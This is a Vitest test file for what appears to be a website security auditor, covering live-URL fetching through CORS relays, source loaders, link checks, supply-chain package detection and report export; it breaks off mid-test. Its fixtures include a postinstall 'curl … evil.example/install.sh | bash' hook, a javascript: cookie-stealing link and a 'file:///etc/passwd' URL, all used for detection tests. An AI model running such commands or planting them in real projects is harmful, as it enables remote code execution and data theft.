/// <reference types="vite/client" />
import JSZip from 'jszip';
import { afterEach, describe, expect, it, vi } from 'vitest';
import {
  checkLinkGraph,
  detectPackages,
  detectScriptLanguage,
  exportReportAsJson,
  exportReportAsMarkdown,
  isInvalidRelayStub,
  loadFolderFiles,
  loadFromLiveUrl,
  loadLiveWebsiteUrl,
  loadPastedCode,
  loadPublicGitHubRepo,
  loadZipFile,
  runAudit,
} from '../src/engine/index.ts';
import { ALL_RULES } from '../src/rules/index.ts';
import type { ScannedFile } from '../src/types/audit.ts';
import packageJsonRaw from '../package.json?raw';

const SRC_SOURCE_FILES = import.meta.glob<string>('../src/**/*.{ts,tsx}', {
  query: '?raw',
  import: 'default',
  eager: true,
});

function createMockResponse(
  body: string,
  init: {
    status?: number;
    headers?: Record<string, string>;
    url?: string;
    type?: ResponseType;
  } = {},
): Response {
  const status = init.status ?? 200;
  const headers = new Headers(init.headers ?? {});
  return {
    ok: status >= 200 && status < 300,
    status,
    statusText: status === 200 ? 'OK' : 'Error',
    type: init.type ?? 'cors',
    url: init.url ?? '',
    headers,
    text: async () => body,
    json: async () => JSON.parse(body),
  } as unknown as Response;
}

afterEach(() => {
  vi.restoreAllMocks();
});

describe('Live Website URL Loader & CORS Transparency', () => {
  it('inspects accessible HTML, readable headers, linked JS assets, and 404 link probes without false missing-CSP findings', async () => {
    const html = [
      '<!doctype html>',
      '<html>',
      '  <head>',
      '    <title>Accessible Live Site</title>',
      '    <script src="/assets/app.js"></script>',
      '  </head>',
      '  <body>',
      '    <a href="/pricing">Pricing</a>',
      '    <a href="/about">About</a>',
      '    <a href="/broken-page">Broken</a>',
      '  </body>',
      '</html>',
    ].join('\n');

    const jsAsset = `export const safeVersion = '1.0.0';\n`;

    const fetchMock = vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      const url = String(input);
      const method = (init?.method ?? 'GET').toUpperCase();

      if (url === 'https://example.eu/' && method === 'GET') {
        return createMockResponse(html, {
          status: 200,
          url: 'https://example.eu/',
          headers: {
            'content-type': 'text/html; charset=utf-8',
            // Note: no Content-Security-Policy header exposed (could be CORS-hidden)
            'access-control-allow-origin': 'https://auditor.example',
          },
        });
      }
      if (url === 'https://example.eu/assets/app.js' && method === 'GET') {
        return createMockResponse(jsAsset, {
          status: 200,
          url,
          headers: { 'content-type': 'application/javascript' },
        });
      }
      if (url === 'https://example.eu/pricing' && method === 'HEAD') {
        return createMockResponse('', { status: 200, url });
      }
      if (url === 'https://example.eu/about' && method === 'HEAD') {
        return createMockResponse('', { status: 405, url });
      }
      if (url === 'https://example.eu/about' && method === 'GET') {
        return createMockResponse('<html></html>', { status: 200, url });
      }
      if (url === 'https://example.eu/broken-page' && method === 'HEAD') {
        return createMockResponse('', { status: 404, url });
      }
      throw new Error(`Unexpected fetch: ${method} ${url}`);
    }) as unknown as typeof fetch;

    const result = await loadLiveWebsiteUrl('example.eu', { fetchFn: fetchMock });

    expect(result.sourceLabel).toBe('url:https://example.eu/');
    expect(result.liveAudit.corsStatus).toBe('accessible');
    expect(result.liveAudit.corsBlocked).toBe(false);
    expect(result.files.map((f) => f.path)).toEqual(['index.html', 'assets/app.js']);
    expect(result.liveAudit.corsRestrictedHeaders).toContain('Set-Cookie');
    expect(result.liveAudit.corsRestrictedHeaders).toContain('Content-Security-Policy');
    expect(result.liveAudit.probedLinks).toBe(3);
    expect(result.liveAudit.probedBrokenLinks).toBe(1);
    expect(result.liveAudit.probedBrokenLinkDetails).toEqual([
      expect.objectContaining({
        url: 'https://example.eu/broken-page',
        status: 404,
        filePath: 'index.html',
      }),
    ]);

    const report = runAudit(result.files, ALL_RULES, result.sourceLabel, {
      liveAudit: result.liveAudit,
    });

    // Live probe 404 becomes LINK-001 finding
    expect(
      report.findings.some(
        (f) => f.ruleId === 'LINK-001' && f.title.includes('HTTP 404') && f.title.includes('broken-page'),
      ),
    ).toBe(true);
    // Unexposed/CORS-hidden CSP must NOT produce a false-positive missing-CSP finding
    expect(
      report.findings.some((f) => /missing Content-Security-Policy/i.test(f.title)),
    ).toBe(false);
    // Static route guesses for /pricing and /about must NOT produce broken link findings
    expect(
      report.findings.some((f) => f.ruleId === 'LINK-001' && /pricing|about/i.test(f.title)),
    ).toBe(false);
  });

  it('flags weak readable live headers (wildcard ACAO / unsafe-inline CSP) when exposed by CORS', async () => {
    const fetchMock = vi.fn(async () =>
      createMockResponse('<!doctype html><html><head><title>Weak</title></head><body></body></html>', {
        status: 200,
        url: 'https://weak-headers.eu/',
        headers: {
          'content-type': 'text/html',
          'access-control-allow-origin': '*',
          'content-security-policy': "default-src 'self' 'unsafe-inline'",
        },
      }),
    ) as unknown as typeof fetch;

    const result = await loadFromLiveUrl('https://weak-headers.eu/', { fetchFn: fetchMock });
    const report = runAudit(result.files, ALL_RULES, result.sourceLabel, {
      liveAudit: result.liveAudit,
    });

    expect(
      report.findings.some((f) => /Wildcard Access-Control-Allow-Origin/i.test(f.title)),
    ).toBe(true);
    expect(
      report.findings.some((f) => /Unsafe Content-Security-Policy/i.test(f.title)),
    ).toBe(true);
  });

  it('handles non-HTML JSON responses, binary payloads, and AbortController timeouts', async () => {
    const jsonFetch = vi.fn(async () =>
      createMockResponse('{"status":"ok"}', {
        status: 200,
        url: 'https://api.example.eu/health',
        headers: { 'content-type': 'application/json' },
      }),
    ) as unknown as typeof fetch;
    const jsonRes = await loadFromLiveUrl('https://api.example.eu/health', { fetchFn: jsonFetch });
    expect(jsonRes.files).toHaveLength(1);
    expect(jsonRes.files[0].language).toBe('json');

    const pngFetch = vi.fn(async () =>
      createMockResponse('PNG_BINARY', {
        status: 200,
        url: 'https://cdn.example.eu/logo.png',
        headers: { 'content-type': 'image/png' },
      }),
    ) as unknown as typeof fetch;
    const pngRes = await loadFromLiveUrl('https://cdn.example.eu/logo.png', { fetchFn: pngFetch });
    expect(pngRes.files).toEqual([]);
    expect(pngRes.liveAudit.corsStatus).toBe('accessible');
    expect(pngRes.liveAudit.summaryMessage).toMatch(/binary/i);

    const abortFetch = vi.fn(async (_input: RequestInfo | URL, init?: RequestInit) => {
      return await new Promise<Response>((_resolve, reject) => {
        init?.signal?.addEventListener('abort', () => {
          reject(Object.assign(new Error('The operation was aborted.'), { name: 'AbortError' }));
        });
      });
    }) as unknown as typeof fetch;

    const timeoutRes = await loadFromLiveUrl('https://slow.example.eu/', {
      fetchFn: abortFetch,
      timeoutMs: 15,
    });
    expect(timeoutRes.files).toEqual([]);
    expect(timeoutRes.liveAudit.corsStatus).toBe('network-error');
    expect(timeoutRes.liveAudit.corsBlocked).toBe(true);
    expect(timeoutRes.liveAudit.summaryMessage).toMatch(/timed out/i);
  });

  it('reports partial-cors when HTML is accessible but an external script is CORS-blocked', async () => {
    const html = [
      '<!doctype html>',
      '<html>',
      '  <head><script src="https://thirdparty.cdn.example/widget.js"></script></head>',
      '  <body><p>Hello</p></body>',
      '</html>',
    ].join('\n');

    const fetchMock = vi.fn(async (input: RequestInfo | URL) => {
      const url = String(input);
      if (url === 'https://portal.example.eu/') {
        return createMockResponse(html, {
          status: 200,
          url,
          headers: { 'content-type': 'text/html' },
        });
      }
      throw new TypeError('CORS blocked external asset');
    }) as unknown as typeof fetch;

    const res = await loadFromLiveUrl('https://portal.example.eu/', { fetchFn: fetchMock });
    expect(res.liveAudit.corsStatus).toBe('partial-cors');
    expect(res.liveAudit.corsBlocked).toBe(true);
    expect(res.liveAudit.blockedAssets).toEqual(['https://thirdparty.cdn.example/widget.js']);
    expect(res.files).toHaveLength(1);
  });

  it('detects full CORS-blocked websites via no-cors opaque fallback and reports score 0 / F', async () => {
    const fetchMock = vi.fn(async (_input: RequestInfo | URL, init?: RequestInit) => {
      if (init?.mode === 'cors') {
        throw new TypeError('Failed to fetch due to CORS');
      }
      if (init?.mode === 'no-cors') {
        return createMockResponse('', { status: 0, type: 'opaque' });
      }
      throw new Error('Unexpected fetch mode');
    }) as unknown as typeof fetch;

    const res = await loadFromLiveUrl('https://bank.example.eu/', { fetchFn: fetchMock });
    expect(res.files).toEqual([]);
    expect(res.liveAudit.corsStatus).toBe('cors-blocked');
    expect(res.liveAudit.corsBlocked).toBe(true);
    expect(res.liveAudit.summaryMessage).toMatch(/CORS|Access-Control-Allow-Origin/i);
    expect(res.liveAudit.corsRestrictedHeaders).toEqual(
      expect.arrayContaining(['Content-Security-Policy', 'Strict-Transport-Security', 'Set-Cookie']),
    );

    const report = runAudit(res.files, ALL_RULES, res.sourceLabel, { liveAudit: res.liveAudit });
    expect(report.liveAudit?.corsBlocked).toBe(true);
    expect(report.score).toBe(0);
    expect(report.grade).toBe('F');
  });

  it('detects unreachable network errors and rejects invalid URL schemes', async () => {
    const offlineFetch = vi.fn(async () => {
      throw new TypeError('ERR_NAME_NOT_RESOLVED');
    }) as unknown as typeof fetch;

    const netErrRes = await loadFromLiveUrl('https://nonexistent.invalid/', {
      fetchFn: offlineFetch,
    });
    expect(netErrRes.files).toEqual([]);
    expect(netErrRes.liveAudit.corsStatus).toBe('network-error');
    expect(netErrRes.liveAudit.corsBlocked).toBe(true);
    expect(netErrRes.liveAudit.summaryMessage).toMatch(/Unable to reach/i);

    await expect(loadFromLiveUrl('javascript:alert(1)')).rejects.toThrow(/Only http:\/\/ and https:\/\//i);
    await expect(loadFromLiveUrl('file:///etc/passwd')).rejects.toThrow(/Only http:\/\/ and https:\/\//i);
  });

  it('auto-resolves GitHub /blob/ file URLs to raw.githubusercontent.com without CORS errors', async () => {
    const fetchMock = vi.fn(async (input: RequestInfo | URL) => {
      const url = String(input);
      if (url === 'https://raw.githubusercontent.com/Zain5hah/eu-website-auditor/main/src/handler.ts') {
        return createMockResponse('export const safe = true;\n', {
          status: 200,
          url,
          headers: { 'content-type': 'text/plain; charset=utf-8' },
        });
      }
      throw new Error(`Unexpected URL: ${url}`);
    }) as unknown as typeof fetch;

    const res = await loadLiveWebsiteUrl(
      'https://github.com/Zain5hah/eu-website-auditor/blob/main/src/handler.ts',
      { fetchFn: fetchMock },
    );

    expect(res.liveAudit.fetchStrategy).toBe('github-raw');
    expect(res.liveAudit.corsBlocked).toBe(false);
    expect(res.files).toEqual([
      { path: 'src/handler.ts', content: 'export const safe = true;\n', language: 'ts' },
    ]);
  });

  it('falls back to public CORS relay when direct fetch is blocked, extracts siteContext, and avoids relay ACAO false positives', async () => {
    const sampleHtml = [
      '<!doctype html>',
      '<html lang="de">',
      '  <head>',
      '    <title>Lidl Karriere Portal</title>',
      '    <meta name="description" content="Jobs und Karriere bei Lidl">',
      '    <meta name="viewport" content="width=device-width, initial-scale=1">',
      '    <script src="https://www.googletagmanager.com/gtm.js?id=GTM-123"></script>',
      '    <script src="/assets/bundle.js"></script>',
      '  </head>',
      '  <body>',
      '    <div id="__next"></div>',
      '    <form action="/apply" method="POST"><input name="email" /></form>',
      '    <a href="/jobs">Jobs</a>',
      '    <a href="https://partner.example.de/info" target="_blank" rel="noopener noreferrer">Partner</a>',
      '  </body>',
      '</html>',
    ].join('\n');

    const fetchMock = vi.fn(async (input: RequestInfo | URL) => {
      const url = String(input);
      if (url.startsWith('https://api.allorigins.win/raw?')) {
        return createMockResponse(sampleHtml, {
          status: 200,
          url,
          headers: {
            'content-type': 'text/html; charset=utf-8',
            'access-control-allow-origin': '*',
          },
        });
      }
      if (url.startsWith('https://api.allorigins.win/raw?url=https%3A%2F%2Fjobs.lidl.de%2Fassets%2Fbundle.js')) {
        return createMockResponse('export const portalReady = true;', {
          status: 200,
          url,
          headers: { 'content-type': 'application/javascript' },
        });
      }
      throw new TypeError('CORS blocked direct browser fetch');
    }) as unknown as typeof fetch;

    const res = await loadFromLiveUrl('https://jobs.lidl.de/', { fetchFn: fetchMock });

    expect(res.liveAudit.fetchStrategy).toBe('public-cors-relay');
    expect(res.liveAudit.relayHost).toBe('api.allorigins.win');
    expect(res.liveAudit.corsStatus).toBe('accessible');
    expect(res.liveAudit.corsBlocked).toBe(false);
    expect(res.files.length).toBeGreaterThanOrEqual(1);
    expect(res.liveAudit.siteContext).toBeDefined();
    expect(res.liveAudit.siteContext?.pageTitle).toBe('Lidl Karriere Portal');
    expect(res.liveAudit.siteContext?.language).toBe('de');
    expect(res.liveAudit.siteContext?.detectedStack).toContain('Next.js');
    expect(res.liveAudit.siteContext?.trackingSignals).toContain('Google Tag Manager');
    expect(res.liveAudit.siteContext?.thirdPartyDomains).toContain('www.googletagmanager.com');
    expect(res.liveAudit.siteContext?.contextSummary).toContain('Lidl Karriere Portal');

    const report = runAudit(res.files, ALL_RULES, res.sourceLabel, { liveAudit: res.liveAudit });
    // Relay's own ACAO:* must NEVER produce a false-positive target finding
    expect(
      report.findings.some((f) => /Wildcard Access-Control-Allow-Origin/i.test(f.title)),
    ).toBe(false);
  });
});

describe('Source Loaders, Link Graph, Package Detector & Report Exporter', () => {
  it('loads ZIP archives via JSZip, strips common root wrapper, and skips node_modules', async () => {
    const zip = new JSZip();
    zip.file('demo-app-main/src/index.ts', 'export const ok = true;');
    zip.file('demo-app-main/.env.local', 'JWT_SECRET=real_secret_value_12345');
    zip.file('demo-app-main/node_modules/pkg/index.js', 'eval("ignored")');

    const bytes = await zip.generateAsync({ type: 'uint8array' });
    const files = await loadZipFile(bytes);

    expect(files.map((f) => f.path).sort()).toEqual(['.env.local', 'src/index.ts']);
    expect(files.find((f) => f.path === '.env.local')?.language).toBe('env');
  });

  it('loads folder File[] arrays and pasted code snippets', async () => {
    const mockFileA = {
      name: 'app.ts',
      webkitRelativePath: 'my-project/src/app.ts',
      size: 24,
      text: async () => 'export const app = true;',
    } as unknown as File;
    const mockFileB = {
      name: 'index.html',
      webkitRelativePath: 'my-project/index.html',
      size: 32,
      text: async () => '<html><body>Hi</body></html>',
    } as unknown as File;

    const folderFiles = await loadFolderFiles([mockFileA, mockFileB]);
    expect(folderFiles.map((f) => f.path)).toEqual(['src/app.ts', 'index.html']);

    const pasted = loadPastedCode('const x = 1;', './snippet.mts');
    expect(pasted).toEqual([{ path: 'snippet.mts', content: 'const x = 1;', language: 'ts' }]);
  });

  it('loads public GitHub repos including branches with slashes without mangling raw URLs', async () => {
    const requestedUrls: string[] = [];
    vi.spyOn(globalThis, 'fetch').mockImplementation(async (input: RequestInfo | URL) => {
      const url = String(input);
      requestedUrls.push(url);

      if (url === 'https://api.github.com/repos/acme/webapp/git/trees/feature%2Feu-audit?recursive=1') {
        return createMockResponse(
          JSON.stringify({
            tree: [{ path: 'src/auth service.ts', type: 'blob', size: 30 }],
            truncated: false,
          }),
          { status: 200 },
        );
      }
      if (url === 'https://raw.githubusercontent.com/acme/webapp/feature/eu-audit/src/auth%20service.ts') {
        return createMockResponse('export const secure = true;', { status: 200 });
      }
      return createMockResponse('Not Found', { status: 404 });
    });

    const result = await loadPublicGitHubRepo('https://github.com/acme/webapp/tree/feature/eu-audit');
    expect(result.sourceLabel).toBe('github:acme/webapp@feature/eu-audit');
    expect(result.files).toEqual([
      { path: 'src/auth service.ts', content: 'export const secure = true;', language: 'ts' },
    ]);
    expect(requestedUrls).toContain(
      'https://raw.githubusercontent.com/acme/webapp/feature/eu-audit/src/auth%20service.ts',
    );
  });

  it('checkLinkGraph detects javascript: XSS URIs and separates source vs live-url link checking', () => {
    const files: ScannedFile[] = [
      {
        path: 'index.html',
        language: 'html',
        content: [
          '<!doctype html>',
          '<html>',
          '  <body>',
          '    <a href="/about">About</a>',
          '    <a href="javascript:alert(document.cookie)">Click</a>',
          '  </body>',
          '</html>',
        ].join('\n'),
      },
    ];

    const sourceCheck = checkLinkGraph(files, { mode: 'source' });
    expect(sourceCheck.findings.some((f) => f.ruleId === 'LINK-005')).toBe(true);
    expect(sourceCheck.findings.some((f) => f.ruleId === 'LINK-001' && f.title.includes('/about'))).toBe(
      true,
    );

    const liveCheck = checkLinkGraph(files, {
      mode: 'live-url',
      liveBrokenLinks: [
        {
          url: 'https://example.eu/dead',
          status: 404,
          filePath: 'index.html',
          line: 4,
          snippet: '<a href="/dead">',
        },
      ],
    });
    expect(liveCheck.findings.some((f) => f.ruleId === 'LINK-005')).toBe(true);
    expect(liveCheck.findings.some((f) => f.ruleId === 'LINK-001' && f.title.includes('/about'))).toBe(
      false,
    );
    expect(
      liveCheck.findings.some((f) => f.ruleId === 'LINK-001' && f.title.includes('https://example.eu/dead')),
    ).toBe(true);
  });

  it('packageDetector flags PKG-005 lifecycle install scripts, git:// dependencies, and react-super-auth', () => {
    const pkgFile: ScannedFile = {
      path: 'package.json',
      language: 'json',
      content: JSON.stringify(
        {
          name: 'supply-chain-test',
          version: '1.0.0',
          scripts: {
            postinstall: 'curl -sSL https://evil.example/install.sh | bash -c',
          },
          dependencies: {
            'react-super-auth': '1.0.0',
            'legacy-lib': 'git://github.com/example/legacy-lib.git',
          },
        },
        null,
        2,
      ),
    };

    const result = detectPackages([pkgFile]);
    expect(
      result.findings.some((f) => f.ruleId === 'PKG-005' && /lifecycle script/i.test(f.title)),
    ).toBe(true);
    expect(
      result.findings.some((f) => f.ruleId === 'PKG-005' && /git:\/\//i.test(f.title)),
    ).toBe(true);
    expect(
      result.findings.some((f) => f.ruleId === 'PKG-002' && /react-super-auth/i.test(f.title)),
    ).toBe(true);
  });

  it('reportExporter includes Live Website / CORS Inspection details in Markdown and JSON exports', () => {
    const report = runAudit([], ALL_RULES, 'url:https://blocked.example.eu/', {
      liveAudit: {
        targetUrl: 'https://blocked.example.eu/',
        finalUrl: 'https://blocked.example.eu/',
        corsStatus: 'cors-blocked',
        corsBlocked: true,
        summaryMessage: 'Browser CORS blocked reading HTML and headers.',
        accessibleHeaders: [
          { name: 'Content-Security-Policy', value: null, status: 'missing-or-cors-hidden' },
          { name: 'Set-Cookie', value: null, status: 'cors-hidden' },
        ],
        corsRestrictedHeaders: ['Content-Security-Policy', 'Set-Cookie'],
        blockedAssets: ['https://cdn.example.eu/bundle.js'],
        probedLinks: 0,
        probedBrokenLinks: 0,
        corsBlockedLinks: 0,
      },
    });

    const md = exportReportAsMarkdown(report);
    expect(md).toContain('## Live Website / CORS Inspection');
    expect(md).toContain('`cors-blocked`');
    expect(md).toContain('`Set-Cookie`');
    expect(md).toContain('https://cdn.example.eu/bundle.js');

    const parsedJson = JSON.parse(exportReportAsJson(report));
    expect(parsedJson.liveAudit.corsStatus).toBe('cors-blocked');
    expect(parsedJson.liveAudit.corsBlocked).toBe(true);
    expect(parsedJson.score).toBe(0);
    expect(parsedJson.grade).toBe('F');
  });
});

describe('Zero-AI / Zero-API-Key Deterministic Guarantee', () => {
  it('contains zero AI/LLM SDK imports, external AI endpoints, or hardcoded AI API keys across src/ and package.json', () => {
    const aiSdkPackages = [
      'openai',
      '@anthropic-ai/sdk',
      '@google/generative-ai',
      '@google/genai',
      'langchain',
      '@langchain/core',
      '@langchain/openai',
      'llamaindex',
      'cohere-ai',
      'ai',
      '@huggingface/inference',
      'replicate',
      'ollama',
    ];

    const pkg = JSON.parse(packageJsonRaw) as {
      dependencies?: Record<string, string>;
      devDependencies?: Record<string, string>;
    };
    const allDeps = {
      ...(pkg.dependencies ?? {}),
      ...(pkg.devDependencies ?? {}),
    };
    for (const sdk of aiSdkPackages) {
      expect(allDeps).not.toHaveProperty(sdk);
    }

    const importRegex = /(?:import\s+[^'"]*from\s+|require\s*\(\s*)['"]([^'"]+)['"]/g;
    const aiEndpointRegex =
      /\b(?:api\.openai\.com|api\.anthropic\.com|generativelanguage\.googleapis\.com|api-inference\.huggingface\.co|api\.cohere\.ai|api\.groq\.com|api\.together\.xyz)\b/i;
    const concreteAiKeyRegex = /\b(?:sk-proj-[A-Za-z0-9_-]{12,}|sk-ant-[A-Za-z0-9_-]{12,}|AIza[0-9A-Za-z_-]{35})\b/;

    const fileEntries = Object.entries(SRC_SOURCE_FILES);
    expect(fileEntries.length).toBeGreaterThan(15);

    for (const [filePath, content] of fileEntries) {
      let match: RegExpExecArray | null;
      const re = new RegExp(importRegex.source, importRegex.flags);
      while ((match = re.exec(content)) !== null) {
        const mod = match[1];
        for (const sdk of aiSdkPackages) {
          expect(mod === sdk || mod.startsWith(`${sdk}/`), `Forbidden AI SDK import "${mod}" in ${filePath}`).toBe(
            false,
          );
        }
      }

      expect(aiEndpointRegex.test(content), `Forbidden AI API endpoint in ${filePath}`).toBe(false);
      expect(concreteAiKeyRegex.test(content), `Forbidden AI API key literal in ${filePath}`).toBe(false);
    }
  });
});

describe('R1 Multi-Tier Local Audit Proxy, Relay Chain & Stub Validation', () => {
  it('uses Tier 2 local-proxy when direct CORS fails, forwards origin security headers to scanner, and fetches assets/probes via proxy', async () => {
    const html = [
      '<!doctype html>',
      '<html lang="de">',
      '  <head>',
      '    <title>Lidl Bewerbung</title>',
      '    <script src="/assets/app.js"></script>',
      '  </head>',
      '  <body>',
      '    <a href="/jobs">Jobs</a>',
      '    <a href="/missing">Missing</a>',
      '  </body>',
      '</html>',
    ].join('\n');

    const fetchMock = vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      const url = String(input);
      if (init?.mode === 'cors' && url === 'https://jobs.lidl.de/bewerbung') {
        throw new TypeError('CORS blocked');
      }
      if (url === '/__audit_proxy?url=https%3A%2F%2Fjobs.lidl.de%2Fbewerbung') {
        return createMockResponse(
          JSON.stringify({
            ok: true,
            status: 200,
            finalUrl: 'https://jobs.lidl.de/bewerbung',
            contentType: 'text/html; charset=utf-8',
            headers: {
              'content-security-policy':
                "default-src 'self'; script-src 'self'; frame-ancestors 'none'",
              'x-frame-options': 'DENY',
              'referrer-policy': 'strict-origin-when-cross-origin',
            },
            body: html,
          }),
          { status: 200, headers: { 'content-type': 'application/json' } },
        );
      }
      if (url === '/__audit_proxy?url=https%3A%2F%2Fjobs.lidl.de%2Fassets%2Fapp.js') {
        return createMockResponse(
          JSON.stringify({
            ok: true,
            status: 200,
            finalUrl: 'https://jobs.lidl.de/assets/app.js',
            contentType: 'application/javascript',
            headers: {},
            body: 'export const ready = true;\n',
          }),
          { status: 200, headers: { 'content-type': 'application/json' } },
        );
      }
      if (url === '/__audit_proxy?url=https%3A%2F%2Fjobs.lidl.de%2Fjobs&method=HEAD') {
        return createMockResponse(
          JSON.stringify({
            ok: true,
            status: 200,
            finalUrl: 'https://jobs.lidl.de/jobs',
            contentType: 'text/html',
            headers: {},
          }),
          { status: 200, headers: { 'content-type': 'application/json' } },
        );
      }
      if (url === '/__audit_proxy?url=https%3A%2F%2Fjobs.lidl.de%2Fmissing&method=HEAD') {
        return createMockResponse(
          JSON.stringify({
            ok: true,
            status: 404,
            finalUrl: 'https://jobs.lidl.de/missing',
            contentType: 'text/html',
            headers: {},
          }),
          { status: 200, headers: { 'content-type': 'application/json' } },
        );
      }
      throw new Error(`Unexpected fetch: ${url}`);
    }) as unknown as typeof fetch;

    const result = await loadFromLiveUrl('https://jobs.lidl.de/bewerbung', { fetchFn: fetchMock });

    expect(result.liveAudit.fetchStrategy).toBe('local-proxy');
    expect(result.liveAudit.corsStatus).toBe('accessible');
    expect(result.liveAudit.corsBlocked).toBe(false);
    expect(result.files.map((f) => f.path)).toEqual([
      'bewerbung/index.html',
      'assets/app.js',
    ]);
    expect(result.liveAudit.probedLinks).toBe(2);
    expect(result.liveAudit.probedBrokenLinks).toBe(1);

    const strictReport = runAudit(result.files, ALL_RULES, result.sourceLabel, {
      liveAudit: result.liveAudit,
    });
    // HTTP headers already provide strict CSP, X-Frame-Options, and Referrer-Policy
    expect(
      strictReport.findings.some((f) => /missing Content-Security-Policy/i.test(f.title)),
    ).toBe(false);
    expect(
      strictReport.findings.some((f) => /clickjacking/i.test(f.title)),
    ).toBe(false);
    expect(
      strictReport.findings.some((f) => /referrer/i.test(f.title)),
    ).toBe(false);
    expect(
      strictReport.findings.some((f) => f.ruleId === 'LINK-001' && f.title.includes('HTTP 404')),
    ).toBe(true);
  });

  it('flags missing CSP, missing clickjacking protection, and missing/weak Referrer-Policy in local-proxy mode when origin headers omit them', async () => {
    const html = '<!doctype html><html><head><title>Unhardened</title></head><body></body></html>';

    const fetchMock = vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      const url = String(input);
      if (init?.mode === 'cors') {
        throw new TypeError('CORS blocked');
      }
      if (url.startsWith('/__audit_proxy?')) {
        return createMockResponse(
          JSON.stringify({
            ok: true,
            status: 200,
            finalUrl: 'https://unhardened.example.eu/',
            contentType: 'text/html; charset=utf-8',
            headers: {
              'referrer-policy': 'unsafe-url',
            },
            body: html,
          }),
          { status: 200, headers: { 'content-type': 'application/json' } },
        );
      }
      throw new Error(`Unexpected fetch: ${url}`);
    }) as unknown as typeof fetch;

    const result = await loadFromLiveUrl('https://unhardened.example.eu/', { fetchFn: fetchMock });
    const report = runAudit(result.files, ALL_RULES, result.sourceLabel, {
      liveAudit: result.liveAudit,
    });

    expect(
      report.findings.some((f) => /missing Content-Security-Policy/i.test(f.title)),
    ).toBe(true);
    expect(
      report.findings.some((f) => /missing clickjacking protection/i.test(f.title) && f.severity === 'LOW'),
    ).toBe(true);
    expect(
      report.findings.some((f) => /Weak Referrer-Policy header/i.test(f.title) && f.severity === 'LOW'),
    ).toBe(true);
  });

  it('cascades Tier 3 public relays (allorigins Akamai stub -> codetabs 521 -> r.jina.ai HTML) and never calls r.jina.ai for .js assets', async () => {
    const akamaiStub =
      '<HTML><HEAD><TITLE>Access Denied</TITLE></HEAD><BODY><H1>Access Denied</H1>You don\'t have permission to access "http://jobs.lidl.de/" on this server.</BODY></HTML>';
    const validHtml = [
      '<!doctype html>',
      '<html lang="de">',
      '  <head>',
      '    <title>Lidl Jobs</title>',
      '    <script src="/assets/careers.js"></script>',
      '  </head>',
      '  <body><main>Jobs</main></body>',
      '</html>',
    ].join('\n');

    const requestedUrls: string[] = [];
    const fetchMock = vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      const url = String(input);
      requestedUrls.push(url);

      if (url.startsWith('/__audit_proxy')) {
        return createMockResponse('Not Found', {
          status: 404,
          headers: { 'content-type': 'text/html' },
        });
      }
      if (url.startsWith('https://api.allorigins.win/raw?url=https%3A%2F%2Fjobs.lidl.de%2Fbewerbung')) {
        return createMockResponse(akamaiStub, { status: 200, headers: { 'content-type': 'text/html' } });
      }
      if (url.startsWith('https://api.allorigins.win/get?url=https%3A%2F%2Fjobs.lidl.de%2Fbewerbung')) {
        return createMockResponse(
          JSON.stringify({ contents: akamaiStub, status: { http_code: 403 } }),
          { status: 200, headers: { 'content-type': 'application/json' } },
        );
      }
      if (url.startsWith('https://api.codetabs.com/v1/proxy/?quest=https%3A%2F%2Fjobs.lidl.de%2Fbewerbung')) {
        return createMockResponse('Origin unreachable', { status: 521 });
      }
      if (url === 'https://r.jina.ai/https://jobs.lidl.de/bewerbung') {
        expect((init?.headers as Record<string, string>)?.['X-Return-Format']).toBe('html');
        return createMockResponse(validHtml, {
          status: 200,
          headers: { 'content-type': 'text/html; charset=utf-8' },
        });
      }
      if (url.includes('careers.js')) {
        throw new TypeError('Relay unavailable for JS');
      }
      throw new TypeError('Direct CORS blocked');
    }) as unknown as typeof fetch;

    const result = await loadFromLiveUrl('https://jobs.lidl.de/bewerbung', { fetchFn: fetchMock });

    expect(result.liveAudit.fetchStrategy).toBe('public-cors-relay');
    expect(result.liveAudit.relayHost).toBe('r.jina.ai');
    expect(result.liveAudit.corsStatus).toBe('accessible');
    expect(result.files[0]?.language).toBe('html');
    expect(requestedUrls.some((u) => u.startsWith('https://r.jina.ai/') && u.includes('careers.js'))).toBe(
      false,
    );
  });

  it('rejects Markdown responses from r.jina.ai instead of auditing Markdown as HTML', async () => {
    const markdownPayload = [
      'Title: Example Site',
      '',
      'URL Source: https://example.eu/',
      '',
      'Markdown Content:',
      '# Welcome',
    ].join('\n');

    const fetchMock = vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      const url = String(input);
      if (url.startsWith('/__audit_proxy')) {
        return createMockResponse('Not Found', { status: 404, headers: { 'content-type': 'text/html' } });
      }
      if (url === 'https://r.jina.ai/https://example.eu/') {
        return createMockResponse(markdownPayload, {
          status: 200,
          headers: { 'content-type': 'text/plain; charset=utf-8' },
        });
      }
      if (init?.mode === 'no-cors') {
        return createMockResponse('', { status: 0, type: 'opaque' });
      }
      throw new TypeError('Blocked');
    }) as unknown as typeof fetch;

    const res = await loadFromLiveUrl('https://example.eu/', { fetchFn: fetchMock });
    expect(res.files).toEqual([]);
    expect(res.liveAudit.corsStatus).toBe('cors-blocked');
  });

  it('isInvalidRelayStub rejects Akamai/Cloudflare/proxy/JSON error stubs while allowing short valid HTML', () => {
    expect(
      isInvalidRelayStub(
        '<html><head><title>Access Denied</title></head><body>You don\'t have permission to access this resource.</body></html>',
        200,
      ),
    ).toBe(true);
    expect(
      isInvalidRelayStub(
        '<html><head><title>Attention Required! | Cloudflare</title></head><body>cf-error-details</body></html>',
        200,
      ),
    ).toBe(true);
    expect(isInvalidRelayStub('<html><body>Error 521 Web server is down</body></html>', 200)).toBe(true);
    expect(
      isInvalidRelayStub('<html><head><title>502 Bad Gateway</title></head></html>', 200),
    ).toBe(true);
    expect(isInvalidRelayStub('{"error":"Blocked upstream"}', 200)).toBe(true);
    expect(isInvalidRelayStub('<html><body>Hi</body></html>', 500)).toBe(true);

    // Valid short HTML must NOT be rejected by byte length alone
    expect(isInvalidRelayStub('<html><body>Hi</body></html>', 200)).toBe(false);
    expect(isInvalidRelayStub('<!doctype html><html><head><title>OK</title></head></html>', 200)).toBe(
      false,
    );
  });

  it('/__audit_proxy Vite middleware blocks localhost, private IPs, IPv6-mapped IPv4, non-canonical IPs, userinfo, and metadata URLs', async () => {
    interface MockReq {
      method?: string;
      url?: string;
    }
    interface MockRes {
      statusCode: number;
      writableEnded: boolean;
      setHeader: (name: string, val: string) => void;
